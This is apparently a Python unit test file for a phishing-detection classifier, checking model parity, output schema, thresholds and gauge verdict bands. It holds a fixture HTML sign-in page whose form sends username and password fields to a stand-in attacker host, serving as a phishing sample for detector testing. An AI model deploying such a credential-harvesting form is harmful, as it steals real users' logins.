import json, math, os, unittest
from unittest import mock
from hyper.analysis import content, content_model as CM, page_features as PF

ST = os.path.join(CM.STACK_DIR, "stacker.json")
FIND = lambda h: (h.split(".")[-2] + "." + h.split(".")[-1] if h.count(".") else h, "")

PAGE = """<html><head><title>Sign in</title></head><body><form action="https://collect.evil-host.top/p.php" method="post">
<input type="text" name="u"><input type="password" name="p"><input type="submit"></form></body></html>"""


class Stacker(unittest.TestCase):
    def test_runtime_matches_training(self):
        d = json.load(open(ST))
        for s in d["parity"]:
            x = s["x"]; r = CM.stack(1 / (1 + math.exp(-x[0])), 1 / (1 + math.exp(-x[1])), dict(zip(PF.FEATURES, x[3:])))
            self.assertAlmostEqual(r["prob_phishing"], s["p"], places=3)

    def test_schema_matches_fuse(self):
        x = json.load(open(ST))["parity"][0]["x"]
        r = CM.stack(.5, .5, dict(zip(PF.FEATURES, x[3:])))
        f = CM.fuse(.5, .5)
        for k in ("prob_phishing", "decision", "prediction_set", "alpha", "contributions"):
            self.assertIn(k, r)
        self.assertTrue({"url", "content"} <= set(r["contributions"]))
        self.assertIn(r["decision"], ("phishing", "legit", "unknown"))
        self.assertIsNone(r["alpha"]); self.assertIn("prediction_set", f)

    def test_missing_inputs_return_none(self):
        x = json.load(open(ST))["parity"][0]["x"]; feats = dict(zip(PF.FEATURES, x[3:]))
        self.assertIsNone(CM.stack(None, .5, feats)); self.assertIsNone(CM.stack(.5, None, feats))
        self.assertIsNone(CM.stack(.5, .5, None)); self.assertIsNone(CM.stack(.5, .5, {"a": 1}))

    def test_content_only_parity_and_no_url_inputs(self):
        d = json.load(open(os.path.join(CM.STACK_DIR, "stacker_content_only.json")))
        self.assertFalse([n for n in d["names"] if "url" in n])
        for s in d["parity"]:
            x = s["x"]; r = CM.stack_content(1 / (1 + math.exp(-x[0])), dict(zip(PF.FEATURES, x[1:])))
            self.assertAlmostEqual(r["prob_phishing"], s["p"], places=3)
        self.assertIsNone(CM.stack_content(None, {})); self.assertIsNone(CM.stack_content(.5, None))

    def test_thresholds_are_ordered(self):
        d = json.load(open(ST)); self.assertLess(d["legit_if_p_below"], d["phishing_if_p_at_least"])

    def test_metadata_records_gate_and_limits(self):
        m = json.load(open(os.path.join(CM.STACK_DIR, "metadata.json")))
        self.assertGreater(m["results"]["stacker_oof"]["roc_auc"], m["results"]["deployed_fusion"]["roc_auc"])
        self.assertTrue(m["limits"])

    def test_end_to_end_page_collects_v2_features(self):
        with mock.patch.object(content, "fetch", return_value=("https://login-bank.example.top/", 200, PAGE, [])):
            out = content.analyze("https://login-bank.example.top/", FIND)
        pf = out.get("page_feats_v2")
        self.assertTrue(pf and set(PF.FEATURES) <= set(pf))
        r = CM.stack(0.7, out["model"]["prob_phishing"], pf)
        self.assertIsNotNone(r); self.assertGreaterEqual(r["prob_phishing"], 0.0)


if __name__ == "__main__":
    unittest.main()


class GaugeBands(unittest.TestCase):
    def test_score_stays_inside_verdict_band(self):
        from hyper.services import url_view as U
        self.assertGreaterEqual(U.gauge_score("Dangerous", 0.5), 75); self.assertLessEqual(U.gauge_score("Safe", 0.9), 29)
        g = U.content_gauge({"status": "unavailable"}); self.assertEqual(g["level"], "Unknown")
        g = U.content_gauge({"status": "ok", "score": 70, "evidence": [], "page_only": {"prob_phishing": 0.2, "decision": "legit"}})
        self.assertEqual(g["level"], "Dangerous")               # strong rule evidence is not hidden by a low model score
        self.assertEqual(U.qr_gauge({"evidence": [{"severity": "high"}], "urls": []})["level"], "Dangerous")
        self.assertEqual(U.qr_gauge({"evidence": [], "urls": ["http://x"]})["level"], "Unknown")
